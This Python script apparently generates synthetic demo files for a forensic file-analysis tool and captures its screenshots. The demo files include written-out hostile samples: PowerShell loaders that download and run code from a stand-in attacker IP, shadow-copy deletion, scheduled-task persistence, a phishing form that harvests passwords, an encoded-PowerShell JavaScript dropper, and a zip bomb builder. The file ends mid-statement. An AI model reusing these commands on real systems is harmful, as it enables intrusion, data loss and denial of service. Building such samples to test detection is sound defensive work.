"""
Create the README screenshots from the real app, with harmless demo files.

    python scripts/capture_screenshots.py [output-folder]

Only the build screenshot (the dashboard):

    SENTINEL_ONLY_SHOT=01-dashboard.png python scripts/capture_screenshots.py [output-folder]

What it does
------------
* Builds synthetic, harmless demo files (night photos with GPS, a 21 KB
  recursive zip bomb, a program renamed to .pdf, an invoice e-mail with a
  ZIP -> JavaScript -> encoded-PowerShell chain, a phishing kit, three Word
  documents that share their edit history, a backdated PDF, two versions of a
  "crime scene" photo, an EML mailbox and a small mixed folder).
* Starts the real main window, analyses the files through the normal app flow
  (history, cases, similar files, lineage, graph, batch, watch, mailbox) and
  grabs the window / dialog widgets with Qt (`grab()`), never the screen.
* The geo panel is drawn by QWebEngine: the Cesium 3-D globe when WebGL is
  available, and the app's own Earth at Night globe (resources/cesium_globe.html,
  NASA Black Marble texture) when it is not. Both are the real widget, nothing
  is faked or painted in.

The user data (history database, settings, signing key) goes to a temporary
folder via DGKN_USER_DIR, so your own data/ is never touched. Everything is
removed again at the end (keep it with SENTINEL_KEEP_DEMO=1).

The demo files are only patterns, never working malware: nothing is executed.
"""
import base64
import io
import os
import random
import re
import shutil
import sys
import tempfile
import time
import zipfile
from email.message import EmailMessage
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

OUT = Path(sys.argv[1]) if len(sys.argv) > 1 else ROOT / "docs" / "screenshots"
# One screenshot for a release: analyse the demo zip bomb and capture the
# dashboard only. All older screenshots are gone since v1.5.0. The value is
# read before Qt starts, so the release capture skips the full gallery.
ONLY_SHOT = (os.environ.get("SENTINEL_ONLY_SHOT") or "").strip()

# ─── Environment (must be set before config/settings is imported) ─────────────
HEADLESS = sys.platform != "win32" and not (os.environ.get("DISPLAY") or os.environ.get("WAYLAND_DISPLAY"))
if HEADLESS:
    os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
    # Software rendering for QtWebEngine (Chromium sandbox needs namespaces/root)
    os.environ.setdefault("QTWEBENGINE_CHROMIUM_FLAGS",
                          "--no-sandbox --disable-gpu --disable-dev-shm-usage --enable-unsafe-swiftshader")

# Neutral demo path: C:\Users\Public on Windows (no user name in the picture)
_public = os.environ.get("PUBLIC")
DEMO = (Path(_public) if _public else Path(tempfile.gettempdir())) / "SENTINEL-Demo"
USER_DIR = Path(tempfile.mkdtemp(prefix="sentinel_capture_"))
os.environ.setdefault("DGKN_USER_DIR", str(USER_DIR))

# Timing helper: every wait is in milliseconds of *event loop* time
DEMO_SEED = 7


# ══════════════════════════════════════════════════════════════════════════════
# Demo files — synthetic and harmless
# ══════════════════════════════════════════════════════════════════════════════
PS_INNER = ("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/s3.ps1'); "
            "vssadmin delete shadows /all /quiet")
ENC_CMD = base64.b64encode(PS_INNER.encode("utf-16-le")).decode()


def _zip_bytes(files, compression=zipfile.ZIP_DEFLATED):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression) as z:
        for name, data in files.items():
            z.writestr(name, data)
    return buf.getvalue()


def make_photo(path: Path, lat, lon, when: str, seed: int, size=(1200, 800)):
    """Synthetic night skyline with GPS + capture time (no real camera data)."""
    import piexif
    from PIL import Image, ImageDraw, ImageFilter
    import numpy as np

    rnd = random.Random(seed)
    w, h = size
    img = Image.new("RGB", (w, h))
    d = ImageDraw.Draw(img)
    for y in range(h):
        t = y / h
        d.line([(0, y), (w, y)], fill=(int(8 + 30 * t), int(12 + 20 * t), int(40 + 50 * (1 - t))))
    for _ in range(180):
        d.point((rnd.randrange(w), rnd.randrange(int(h * 0.55))), fill=(230, 230, 255))
    x = 0
    while x < w:
        bw, bh = rnd.randint(60, 150), rnd.randint(140, 500)
        d.rectangle([x, h - bh, x + bw, h], fill=(10, 14, 22))
        for wy in range(h - bh + 12, h - 10, 18):
            for wx in range(x + 8, x + bw - 8, 14):
                if rnd.random() < 0.35:
                    d.rectangle([wx, wy, wx + 6, wy + 9], fill=(255, rnd.randint(170, 220), 90))
        x += bw + rnd.randint(4, 20)
    img = img.filter(ImageFilter.GaussianBlur(0.6))
    # Sensor noise, otherwise identical window blocks look like a copy-move forgery
    arr = np.asarray(img).astype(np.int16)
    arr += np.random.default_rng(seed).normal(0, 6, arr.shape).astype(np.int16)
    img = Image.fromarray(np.clip(arr, 0, 255).astype(np.uint8))
    img.save(path, "JPEG", quality=92)

    def dms(value):
        deg = int(abs(value))
        minutes = int((abs(value) - deg) * 60)
        seconds = round((abs(value) - deg - minutes / 60) * 3600 * 100)
        return ((deg, 1), (minutes, 1), (seconds, 100))

    gps = {piexif.GPSIFD.GPSLatitudeRef: b"N" if lat >= 0 else b"S",
           piexif.GPSIFD.GPSLatitude: dms(lat),
           piexif.GPSIFD.GPSLongitudeRef: b"E" if lon >= 0 else b"W",
           piexif.GPSIFD.GPSLongitude: dms(lon)}
    zeroth = {piexif.ImageIFD.Make: b"DGKN", piexif.ImageIFD.Model: b"Demo-Cam",
              piexif.ImageIFD.Software: b"Adobe Photoshop 25.0"}
    exif = {piexif.ExifIFD.DateTimeOriginal: when.encode(),
            piexif.ExifIFD.DateTimeDigitized: when.encode()}
    piexif.insert(piexif.dump({"0th": zeroth, "Exif": exif, "GPS": gps}), str(path))
    return path


def make_zip_bomb(path: Path):
    """42.zip style: about 21 KB on disk, over 1 GB unpacked. Never extracted.

    The inner payload is bzip2-compressed, the outer levels are stored, so the
    file stays tiny while the recursive expansion factor explodes."""
    inner = _zip_bytes({"payload.bin": b"\x00" * (60 << 20)}, compression=zipfile.ZIP_BZIP2)
    data = inner
    for level in range(3):
        data = _zip_bytes({f"lvl{level}_{i}.zip": data for i in range(4)},
                          compression=zipfile.ZIP_STORED)
    path.write_bytes(data)
    return path


def make_disguised_program(path: Path):
    """A harmless real program (this Python) renamed to .pdf."""
    shutil.copy(sys.executable, path)
    return path


def make_chain_mail(path: Path):
    """Invoice mail: ZIP -> JavaScript -> Base64 PowerShell (payload chain)."""
    js = ('new ActiveXObject("WScript.Shell").Run('
          f'"powershell -w hidden -EncodedCommand {ENC_CMD}");')
    zip_data = _zip_bytes({"Rechnung_0412.js": js,
                           "Kontodaten.txt": "IBAN DE00 0000 0000 0000 0000 00\n"})
    mail = EmailMessage()
    mail["From"] = "billing@pay-portal.invalid"
    mail["To"] = "buchhaltung@firma.invalid"
    mail["Subject"] = "Rechnung_0412"           # plain ASCII: becomes the file name
    mail["Date"] = "Tue, 15 Sep 2026 08:12:00 +0000"
    mail.set_content("Guten Tag,\n\nanbei die offene Rechnung. Bitte prüfen Sie die Kontodaten.\n")
    mail.add_attachment(zip_data, maintype="application", subtype="octet-stream",
                        filename="Rechnung_0412.zip")
    path.write_bytes(bytes(mail))
    return path


def make_phishing_kit(folder: Path):
    """Two phishing pages and a loader that share infrastructure (IOC graph)."""
    (folder / "pay-portal_login.html").write_text(
        '<html><head><title>Konto gesperrt</title></head><body>'
        '<form action="https://pay-portal.invalid/collect"><input type="password" name="pw"></form>'
        '<script>fetch("https://api.telegram.org/bot1/sendMessage")</script></body></html>')
    (folder / "mahnung_0412.html").write_text(
        '<html><body><p>Letzte Mahnung</p>'
        '<a href="https://pay-portal.invalid/m/0412">Jetzt bezahlen</a>'
        '<script src="https://pay-portal.invalid/js/track.js"></script></body></html>')
    (folder / "loader_v1.ps1").write_text(
        '$ErrorActionPreference = "SilentlyContinue"\n'
        "powershell -w hidden -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')\"\n"
        "# stage 2: https://pay-portal.invalid/stage\n"
        "schtasks /create /tn Update /tr powershell /sc minute /mo 30\n"
        "vssadmin delete shadows /all /quiet\n")
    (folder / "loader_v2.ps1").write_text(
        '$ErrorActionPreference = "SilentlyContinue"\n'
        "powershell -w hidden -nop -c \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/b.ps1')\"\n"
        "# stage 2: https://pay-portal.invalid/stage\n"
        "schtasks /create /tn Update /tr powershell /sc minute /mo 30\n"
        "vssadmin delete shadows /all /quiet\n")
    (folder / "notiz.txt").write_text("Einkauf: Milch, Brot\nhttps://shop.example.invalid/\n")
    return folder


def make_docx(path: Path, rsids, root="00A1B2C3"):
    """Word file with a chosen RSID history (survives renaming)."""
    import docx
    docx.Document().save(path)
    tmp = path.with_suffix(".tmp")
    with zipfile.ZipFile(path) as zin, zipfile.ZipFile(tmp, "w", zipfile.ZIP_DEFLATED) as zout:
        for zi in zin.infolist():
            data = zin.read(zi)
            if zi.filename == "word/settings.xml":
                block = (f'<w:rsids><w:rsidRoot w:val="{root}"/>'
                         + "".join(f'<w:rsid w:val="{r}"/>' for r in rsids) + "</w:rsids>")
                data = re.sub(rb"<w:rsids>.*?</w:rsids>", block.encode(), data, flags=re.S)
                if b"<w:rsids>" not in data:
                    data = data.replace(b"</w:settings>", block.encode() + b"</w:settings>")
            zout.writestr(zi, data)
    shutil.move(tmp, path)
    return path


def make_backdated_pdf(path: Path):
    """A contract that calls itself "2019", but its metadata says it was made in
    2026 – months after the file was last written. That is a timestamp contradiction."""
    import pikepdf
    pdf = pikepdf.new()
    pdf.add_blank_page(page_size=(420, 595))
    with pdf.open_metadata() as meta:
        meta["dc:title"] = "Rahmenvertrag 2019"
    pdf.docinfo["/CreationDate"] = "D:20260601100000Z"
    pdf.docinfo["/ModDate"] = "D:20260602103000Z"
    pdf.docinfo["/Producer"] = "Acrobat Distiller"
    pdf.save(path)
    old = time.mktime((2025, 11, 4, 9, 12, 0, 0, 0, -1))
    os.utime(path, (old, old))
    return path


def make_crime_scene(folder: Path):
    """Two versions of one photo: the car in front of the house is gone."""
    from PIL import Image, ImageDraw, ImageFilter
    import numpy as np

    rnd = random.Random(21)
    w, h = 900, 560
    img = Image.new("RGB", (w, h))
    d = ImageDraw.Draw(img)
    for y in range(h):
        t = y / h
        d.line([(0, y), (w, y)], fill=(int(120 + 40 * t), int(140 + 30 * t), int(165 + 25 * t)))
    d.rectangle([0, int(h * 0.62), w, h], fill=(96, 104, 92))          # street
    d.rectangle([60, 120, 420, int(h * 0.62)], fill=(178, 170, 158))    # house
    for wy in range(150, int(h * 0.55), 60):
        for wx in range(90, 400, 80):
            d.rectangle([wx, wy, wx + 40, wy + 34], fill=(70, 90, 110))
    d.polygon([(60, 120), (240, 50), (420, 120)], fill=(140, 88, 76))   # roof
    x = 460
    while x < w:
        bw = rnd.randint(50, 110)
        d.rectangle([x, 210, x + bw, int(h * 0.62)], fill=(150, 148, 140))
        x += bw + 10
    img = img.filter(ImageFilter.GaussianBlur(0.4))
    arr = np.asarray(img).astype(np.int16)
    arr += np.random.default_rng(21).normal(0, 4, arr.shape).astype(np.int16)
    base = np.clip(arr, 0, 255).astype(np.uint8)

    before = Image.fromarray(base)
    d = ImageDraw.Draw(before)
    d.rectangle([110, int(h * 0.48), 330, int(h * 0.60)], fill=(28, 34, 48))   # car body
    d.rectangle([140, int(h * 0.42), 300, int(h * 0.50)], fill=(40, 48, 66))   # roof
    d.ellipse([130, int(h * 0.56), 172, int(h * 0.61)], fill=(16, 18, 22))
    d.ellipse([272, int(h * 0.56), 314, int(h * 0.61)], fill=(16, 18, 22))
    before.save(folder / "Tatort_aufnahme.jpg", "JPEG", quality=92)

    after = Image.fromarray(base).copy()
    after.save(folder / "Tatort_nachbearbeitet.jpg", "JPEG", quality=92)
    return folder / "Tatort_aufnahme.jpg", folder / "Tatort_nachbearbeitet.jpg"


def make_mailbox(folder: Path):
    """Small EML export: two phishing mails with attachments, one harmless."""
    folder.mkdir(parents=True, exist_ok=True)
    chain = folder / "0412_rechnung.eml"
    make_chain_mail(chain)
    m = EmailMessage()
    # Display name pretends to be the company mailbox, the real sender is not
    m["From"] = "Buchhaltung <billing@pay-portal.invalid>"
    m["To"] = "buchhaltung@firma.invalid"
    m["Subject"] = "Mahnung_0412"
    m["Date"] = "Wed, 16 Sep 2026 07:44:00 +0000"
    m.set_content("Bitte zahlen Sie sofort: https://pay-portal.invalid/m/0412\n")
    m.add_alternative('<html><body><p>Letzte Mahnung.</p>'
                       '<a href="https://pay-portal.invalid/m/0412">konto.firma.invalid/anmeldung</a>'
                       '</body></html>', subtype="html")
    (folder / "0413_mahnung.eml").write_bytes(bytes(m))
    m2 = EmailMessage()
    m2["From"] = "hr@firma.invalid"
    m2["To"] = "buchhaltung@firma.invalid"
    m2["Subject"] = "Kantine_Speiseplan"
    m2["Date"] = "Wed, 16 Sep 2026 09:02:00 +0000"
    m2.set_content("Diese Woche: Suppe, Salat, Auflauf.\n")
    (folder / "0414_kantine.eml").write_bytes(bytes(m2))
    return folder


def make_demo_files():
    """Build all demo files. Returns a dict of the paths the flow needs."""
    DEMO.mkdir(parents=True, exist_ok=True)
    triage = DEMO / "Triage"
    campaign = DEMO / "Campaign"
    docs = DEMO / "Documents"
    photos = DEMO / "Photos"
    files = DEMO / "Files"
    mailbox = DEMO / "Postfach-Export-2026-09"
    watch = DEMO / "Watch"
    for d in (triage, campaign, docs, photos, files, watch):
        d.mkdir(parents=True, exist_ok=True)

    bomb = make_zip_bomb(triage / "Bewerbungsunterlagen.zip")
    fake = make_disguised_program(triage / "Rechnung_2026-09.pdf")

    berlin = make_photo(photos / "IMG_2026-09-14_Berlin.jpg", 52.5163, 13.3777,
                        "2026:09:14 21:37:00", 7)
    leipzig = make_photo(photos / "IMG_2026-09-14_Leipzig.jpg", 51.3397, 12.3731,
                         "2026:09:14 22:05:00", 8, size=(1000, 700))
    paris = make_photo(photos / "IMG_2026-09-15_Paris.jpg", 48.8566, 2.3522,
                       "2026:09:15 00:05:00", 9, size=(1000, 700))
    berlin2 = make_photo(photos / "IMG_2026-09-15_Berlin.jpg", 52.5200, 13.4050,
                         "2026:09:15 00:20:00", 10, size=(1000, 700))

    make_phishing_kit(campaign)
    mail = make_chain_mail(campaign / "Rechnung_0412.eml")

    make_docx(docs / "Vertrag_88_v1.docx", ["00A1B2C3", "00B00001"])
    make_docx(docs / "Vertrag_88_v2.docx", ["00A1B2C3", "00B00001", "00C00002"])
    make_docx(docs / "Vertrag_88_Anwalt.docx", ["00A1B2C3", "00B00001", "00D00003"])
    backdated = make_backdated_pdf(docs / "Rahmenvertrag_2019.pdf")

    before, after = make_crime_scene(photos)

    make_mailbox(mailbox)
    (watch / "download.txt").write_text("Bereits vorhandene Datei\n")

    # Mixed folder for the batch scan (sorted by risk in the table)
    for src, name in ((bomb, "Bewerbungsunterlagen.zip"), (fake, "Rechnung_2026-09.pdf"),
                      (campaign / "pay-portal_login.html", "pay-portal_login.html"),
                      (campaign / "loader_v1.ps1", "loader.ps1"),
                      (campaign / "notiz.txt", "notiz.txt"),
                      (docs / "Vertrag_88_v1.docx", "Vertrag_88_v1.docx")):
        shutil.copy(src, files / name)
    make_photo(files / "IMG_0031.jpg", 48.1366, 11.5770, "2026:08:02 18:20:00", 12, size=(700, 500))

    return {"bomb": bomb, "fake": fake, "berlin": berlin, "leipzig": leipzig, "paris": paris,
            "berlin2": berlin2, "mail": mail, "campaign": campaign, "docs": docs,
            "backdated": backdated, "before": before, "after": after, "mailbox": mailbox,
            "files": files, "watch": watch,
            "loader_v1": campaign / "loader_v1.ps1", "loader_v2": campaign / "loader_v2.ps1",
            "docx_v1": docs / "Vertrag_88_v1.docx", "docx_v2": docs / "Vertrag_88_v2.docx",
            "docx_lawyer": docs / "Vertrag_88_Anwalt.docx"}


# ══════════════════════════════════════════════════════════════════════════════
# Qt / app helpers
# ══════════════════════════════════════════════════════════════════════════════
def webgl_available(app):
    """True if a WebGL context can be created (the Cesium globe needs it)."""
    try:
        from PyQt6.QtWebEngineWidgets import QWebEngineView
    except ImportError:
        return False
    from PyQt6.QtCore import QEventLoop, QTimer
    probe = QWebEngineView()
    probe.resize(200, 150)
    state = {"value": False, "done": False}

    def on_done(ok):
        if not ok:
            state["done"] = True
            return
        probe.page().runJavaScript(
            "!!document.createElement('canvas').getContext('webgl')",
            lambda v: (state.update(value=bool(v), done=True)))

    probe.loadFinished.connect(on_done)
    probe.setHtml("<html><body></body></html>")
    loop = QEventLoop()
    timer = QTimer()
    timer.timeout.connect(lambda: state["done"] and loop.quit())
    timer.start(150)
    QTimer.singleShot(8000, loop.quit)
    loop.exec()
    timer.stop()
    probe.deleteLater()
    return state["value"]


class Capture:
    """Owns the window, the output folder and the bookkeeping."""

    def __init__(self, app, window, out: Path, globe_ok: bool):
        self.app = app
        self.w = window
        self.out = out
        self.globe_ok = globe_ok
        self.done = []
        self.skipped = []
        self.kept = []
        out.mkdir(parents=True, exist_ok=True)

    # ── shots ─────────────────────────────────────────────────────────
    def shot(self, name, widget=None):
        from PyQt6.QtGui import QPainter
        self.app.processEvents()
        target = widget or self.w
        pix = target.grab()
        if widget is None:
            web = getattr(self.w.dashboard, "web", None)
            if web is not None and web.isVisible():
                globe = web.grab()
                pos = web.mapTo(self.w, web.rect().topLeft())
                p = QPainter(pix)
                p.drawPixmap(pos, globe)
                p.end()
        path = self.out / name
        pix.save(str(path))
        self.done.append(name)
        print(f"  saved  {name}  ({pix.width()}x{pix.height()})", flush=True)

    def globe_shot(self, name):
        """Capture the dashboard with the geo panel.

        With WebGL the panel shows the Cesium 3-D globe; without it the same
        page draws the Earth at Night texture on a 2-D sphere. Both are real.
        """
        self.shot(name)

    def skip(self, name, reason):
        self.skipped.append((name, reason))
        print(f"  SKIP   {name}  — {reason}", flush=True)

    # ── navigation ────────────────────────────────────────────────────
    def goto(self, index, tab=None):
        self.w._goto(index)
        for attr, idx in (("btn_dashboard", 0), ("btn_analysis", 1), ("btn_ai", 2),
                          ("btn_copytrace", 3), ("btn_thumbs", 4), ("btn_log", 5),
                          ("btn_history", 6), ("btn_batch", 7), ("btn_watch", 8),
                          ("btn_graph", 9)):
            if idx == index:
                getattr(self.w, attr).setChecked(True)
        if tab is not None:
            self.w.analysis.tabs.setCurrentIndex(self.tab(tab))

    def tab(self, name, default=0):
        tabs = self.w.analysis.tabs
        for i in range(tabs.count()):
            if tabs.tabText(i).upper().startswith(name.upper()):
                return i
        return default

    def case(self, case_id):
        """Make `case_id` the active case (new analyses are filed there)."""
        self.w.history.reload_cases(select_id=case_id)
        self.app.processEvents()

    def load(self, path):
        self.w._load_file(str(path))

    def analysis_done(self, path):
        name = Path(path).name
        res = self.w._current_result or {}
        return (not self.w._analyzing and (res.get("file") or {}).get("name") == name)


# ══════════════════════════════════════════════════════════════════════════════
# Flow control: a generator yields ("delay", ms) or ("wait", (pred, ms, label))
# ══════════════════════════════════════════════════════════════════════════════
def drive(app, gen):
    def advance():
        try:
            kind, arg = next(gen)
        except StopIteration:
            app.quit()
            return
        except Exception as e:            # error inside the flow → stop cleanly
            import traceback
            traceback.print_exc()
            print(f"FLOW ERROR: {e}", flush=True)
            app.quit()
            return
        if kind == "delay":
            from PyQt6.QtCore import QTimer
            QTimer.singleShot(int(arg), advance)
            return
        from PyQt6.QtCore import QTimer
        pred, timeout, label = arg
        start = time.time()

        def poll():
            try:
                ok = bool(pred())
            except Exception:
                ok = False
            if ok:
                advance()
                return
            if (time.time() - start) * 1000 > timeout:
                print(f"  (timeout after {timeout} ms: {label})", flush=True)
                advance()
                return
            QTimer.singleShot(200, poll)

        poll()

    from PyQt6.QtCore import QTimer
    QTimer.singleShot(0, advance)


def delay(ms):
    return ("delay", ms)


def wait_for(pred, timeout=30000, label="state"):
    return ("wait", (pred, timeout, label))


# ══════════════════════════════════════════════════════════════════════════════
# Main
# ══════════════════════════════════════════════════════════════════════════════
def main():
    os.environ.setdefault("QT_ENABLE_HIGHDPI_SCALING", "1")

    from PyQt6.QtCore import Qt, QTimer, QUrl
    from PyQt6.QtGui import QFont, QFontDatabase
    from PyQt6.QtWidgets import QApplication

    from config.settings import FONT_MONO
    from gui.styles import qss_main
    # Import before QApplication: QtWebEngine needs the OpenGL context sharing
    from gui.main_window import MainWindow

    demo = make_demo_files()
    OUT.mkdir(parents=True, exist_ok=True)

    app = QApplication(sys.argv[:1] or ["capture"])
    app.setStyleSheet(qss_main())
    families = set(QFontDatabase.families())
    app.setFont(QFont(FONT_MONO if FONT_MONO in families else "Consolas", 10))

    globe_ok = webgl_available(app)
    print(f"WebGL for the 3-D globe: {'available' if globe_ok else 'NOT available'}", flush=True)

    w = MainWindow()
    w.setWindowFlag(Qt.WindowType.WindowStaysOnTopHint, True)
    screen = app.primaryScreen().availableGeometry()
    # Full desktop: fit the window. Headless (offscreen) screen is tiny, so keep 1680×1000.
    width, height = 1680, 1000
    if screen.width() >= 1400:
        width, height = min(width, screen.width() - 40), min(height, screen.height() - 40)
    w.resize(max(width, 1400), max(height, 860))
    if screen.width() > 200:
        w.move(screen.x() + max(0, (screen.width() - w.width()) // 2),
               screen.y() + max(0, (screen.height() - w.height()) // 2))
    w.show()
    w.raise_()
    w.activateWindow()
    app.processEvents()

    cap = Capture(app, w, OUT, globe_ok)

    # Without WebGL the globe page switches to the app's wireframe fallback by itself.

    db = w.history.db
    cases = {}
    for key, name in (("campaign", "Campaign · pay-portal.invalid"),
                      ("alibi", "Alibi check · 2026-114"),
                      ("docs", "Document audit · Vertrag 88/2026")):
        try:
            cases[key] = db.create_case(name, "Demo case created by capture_screenshots.py")
        except ValueError:
            cases[key] = next((c["id"] for c in db.list_cases() if c["name"] == name), None)
    w.history.reload_cases()

    flow_out = {}          # results the later steps reuse

    def flow():
        # ── 0 · One build screenshot: dashboard only ─────────────────
        if ONLY_SHOT:
            cap.load(demo["bomb"])
            yield wait_for(lambda: cap.analysis_done(demo["bomb"]), 60000, "zip bomb analysis")
            cap.goto(0)
            yield delay(1200)
            cap.shot(ONLY_SHOT)
            return

        # ── 1 · Zip bomb: dashboard + threats ────────────────────────
        cap.load(demo["bomb"])
        yield wait_for(lambda: cap.analysis_done(demo["bomb"]), 60000, "zip bomb analysis")
        cap.goto(0)
        yield delay(1200)
        cap.shot("01-dashboard-zipbomb.png")
        cap.goto(1, "THREATS")
        yield delay(700)
        cap.shot("02-threats-zipbomb.png")

        # ── 2 · Disguised program: overview ──────────────────────────
        cap.load(demo["fake"])
        yield wait_for(lambda: cap.analysis_done(demo["fake"]), 60000, "disguised program analysis")
        cap.goto(1, "OVERVIEW")
        yield delay(700)
        cap.shot("03-overview-disguised-exe.png")

        # ── 3 · GPS photo on the globe + sandbox preview ─────────────
        cap.load(demo["berlin"])
        yield wait_for(lambda: cap.analysis_done(demo["berlin"]), 90000, "photo analysis")
        cap.goto(0)
        yield delay(1500)
        cap.globe_shot("04-dashboard-globe-gps.png")   # Cesium 3-D; kept when WebGL is missing
        cap.goto(1, "PREVIEW")
        yield delay(800)
        cap.shot("05-sandbox-preview.png")

        # ── 4 · Payload chain (mail → zip → js → encoded PS) ─────────
        cap.case(cases["campaign"])
        cap.load(demo["mail"])
        yield wait_for(lambda: cap.analysis_done(demo["mail"]), 90000, "mail chain analysis")
        flow_out["chain"] = w._current_result
        flow_out["chain_id"] = w._last_history_id
        cap.goto(1, "CHAIN")
        yield delay(900)
        cap.shot("14-payload-chain.png")

        # ── 5 · Detective mode (offline, rule-based) ─────────────────
        cap.goto(2)
        w.ai_panel.load_result(flow_out["chain"])
        try:
            rows = db.similar(w._last_history_id or 0)
        except Exception:
            rows = []
        w.ai_panel.set_context(similar=rows)
        w.ai_panel.run_detective()
        yield delay(900)
        try:                                   # show the evidence list from the top
            w.ai_panel.txt.verticalScrollBar().setValue(0)
        except Exception:
            pass
        yield delay(200)
        cap.shot("16-detective.png")

        # ── 6 · ATT&CK matrix + similar variants ─────────────────────
        cap.load(demo["loader_v1"])
        yield wait_for(lambda: cap.analysis_done(demo["loader_v1"]), 60000, "loader v1 analysis")
        cap.goto(1, "ATT")
        yield delay(800)
        cap.shot("09-attack-matrix.png")

        cap.load(demo["loader_v2"])
        yield wait_for(lambda: cap.analysis_done(demo["loader_v2"]), 60000, "loader v2 analysis")
        cap.goto(1, "SIMILAR")
        yield delay(900)
        cap.shot("11-similar.png")

        # ── 7 · Timeline: backdated PDF ──────────────────────────────
        cap.case(cases["docs"])
        cap.load(demo["backdated"])
        yield wait_for(lambda: cap.analysis_done(demo["backdated"]), 60000, "backdated PDF analysis")
        cap.goto(1, "TIMELINE")
        yield delay(800)
        cap.shot("10-timeline.png")

        # ── 8 · Document lineage (Word RSIDs) ────────────────────────
        for key in ("docx_v1", "docx_lawyer", "docx_v2"):
            cap.load(demo[key])
            yield wait_for(lambda k=key: cap.analysis_done(demo[k]), 60000, f"{key} analysis")
        cap.goto(1, "LINEAGE")
        yield delay(900)
        cap.shot("17-lineage.png")

        # ── 9 · Movement profile (impossible leg) ────────────────────
        cap.case(cases["alibi"])
        for key in ("berlin2", "leipzig", "paris"):
            cap.load(demo[key])
            yield wait_for(lambda k=key: cap.analysis_done(demo[k]), 90000, f"{key} analysis")
        w.history.reload_cases(select_id=cases["alibi"])
        w.history.refresh()
        app.processEvents()
        route_dlg = w.history.show_route(exec_dialog=False)
        route_dlg.show()
        app.processEvents()
        yield delay(900)
        cap.shot("18-route.png", route_dlg)
        route_dlg.close()

        # ── 10 · Before/after diff (retouched photo) ─────────────────
        w.history.reload_cases(select_id=None)
        cap.load(demo["before"])
        yield wait_for(lambda: cap.analysis_done(demo["before"]), 90000, "photo before analysis")
        res_before = dict(w._current_result or {})
        cap.load(demo["after"])
        yield wait_for(lambda: cap.analysis_done(demo["after"]), 90000, "photo after analysis")
        res_after = dict(w._current_result or {})
        from gui.diff_dialog import DiffDialog
        diff_dlg = DiffDialog(w, res_before, res_after, run_async=False)
        diff_dlg.show()
        app.processEvents()
        yield delay(1000)
        cap.shot("19-diff.png", diff_dlg)
        diff_dlg.close()

        # ── 11 · IOC graph + generated YARA rule ─────────────────────
        cap.case(cases["campaign"])
        cap.goto(9)
        w.graph.reload_scopes()
        w.graph.rebuild()
        app.processEvents()
        yield delay(900)
        if w.graph.lst_clusters.count():
            w.graph.lst_clusters.setCurrentRow(0)
            app.processEvents()
            yield delay(600)
        cap.shot("12-ioc-graph.png")

        cluster = w.graph._selected_cluster()
        if cluster:
            from core import intel
            from gui.intel_dialog import RuleDialog
            rule = intel.cluster_rule(db, w.graph.graph, cluster)
            if rule:
                rule_dlg = RuleDialog(w, db, rule)
                rule_dlg.show()
                app.processEvents()
                yield delay(900)
                cap.shot("15-yara-rule.png", rule_dlg)
                rule_dlg.close()
            else:
                cap.skip("15-yara-rule.png", "the selected cluster shares no IOC to build a rule from")
        else:
            cap.skip("15-yara-rule.png", "the demo files produced no IOC cluster")

        # ── 12 · Mailbox scan ────────────────────────────────────────
        w.history.reload_cases()
        w.batch.scan_mailbox(str(demo["mailbox"]), run_async=False)
        yield wait_for(lambda: not w.batch.busy, 180000, "mailbox scan")
        cap.goto(7)
        yield delay(800)
        cap.shot("20-mailbox.png")

        # ── 13 · Batch scan of a folder ──────────────────────────────
        w.batch.start_scan([str(demo["files"])])
        yield wait_for(lambda: not w.batch.busy, 180000, "batch scan")
        cap.goto(7)
        yield delay(800)
        cap.shot("06-batch-scan.png")

        # ── 14 · History with cases ──────────────────────────────────
        w.history.reload_cases()
        w.history.cmb_case.setCurrentIndex(0)
        w.history.refresh()
        cap.goto(6)
        yield delay(800)
        cap.shot("07-history-cases.png")

        # ── 15 · Live folder watch ───────────────────────────────────
        watcher = demo["watch"]
        w.watch.add_folder(str(watcher))
        w.watch.start()
        yield delay(2500)                                   # let the watcher prime
        (watcher / "Rechnung_2026-09_0412.html").write_text(
            '<html><body><form action="https://pay-portal.invalid/collect">'
            '<input type="password" name="p"></form></body></html>')
        (watcher / "setup_loader.ps1").write_text(
            "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')\n"
            "schtasks /create /tn Upd /tr powershell /sc minute /mo 30\n")
        (watcher / "notizen.txt").write_text("harmlos\n")
        yield wait_for(lambda: w.watch._checked >= 2, 90000, "folder watch results")
        cap.goto(8)
        yield delay(900)
        cap.shot("08-watch-folder.png")
        w.watch.stop()

        # ── 16 · Forensic report (real HTML + hybrid .sig) ───────────
        try:
            from core.report import file_report_html, write_report
            from gui.report_dialog import sign_and_stamp
            from PyQt6.QtWebEngineWidgets import QWebEngineView
            chain_id = flow_out.get("chain_id")
            chain_res = db.get_result(chain_id) if chain_id else (flow_out.get("chain") or {})
            similar = db.similar(chain_id) if chain_id else []
            html_text = file_report_html(chain_res, examiner="M. Wagner · DGKN@Labs", similar=similar)
            report_path = Path(USER_DIR) / "reports" / "report_demo.html"
            write_report(html_text, report_path)
            sign_and_stamp(report_path, "M. Wagner · DGKN@Labs")   # real .sig next to the file
            view = QWebEngineView()
            view.setWindowTitle("SENTINEL-F · forensic report")
            view.resize(1680, 1000)
            loaded = {"ok": False}
            view.loadFinished.connect(lambda ok: loaded.update(ok=bool(ok)))
            view.load(QUrl.fromLocalFile(str(report_path.resolve())))
            view.show()
            yield wait_for(lambda: loaded["ok"], 30000, "report rendering")
            view.page().runJavaScript("document.documentElement.style.overflow='hidden';")
            yield delay(1500)
            cap.shot("13-report-signed.png", view)
            view.close()
        except Exception as e:
            cap.skip("13-report-signed.png", f"report window failed: {e}")

        # ── 17 · AI resource guard (sample values for a GPU host) ────
        from engines.ollama_client import GuardStatus
        cap.goto(2)
        w.ai_panel.load_result(flow_out["chain"])
        w.ai_panel._clear_output()
        w.ai_panel._status_seq += 1
        w.ai_panel._on_status(True, "online · model loaded (1 total)")
        demo_status = GuardStatus(
            model=w.ai_panel.client.model, installed=True, loaded=False,
            ram_free_mb=12288, ram_required_mb=2912,
            vram_free_mb=6144, vram_total_mb=8192,
            mode="GPU", blocked=False,
            reason="Enough free RAM; a new model can use the GPU.",
            ram_detail="2400 MB model + 512 MB headroom",
        )
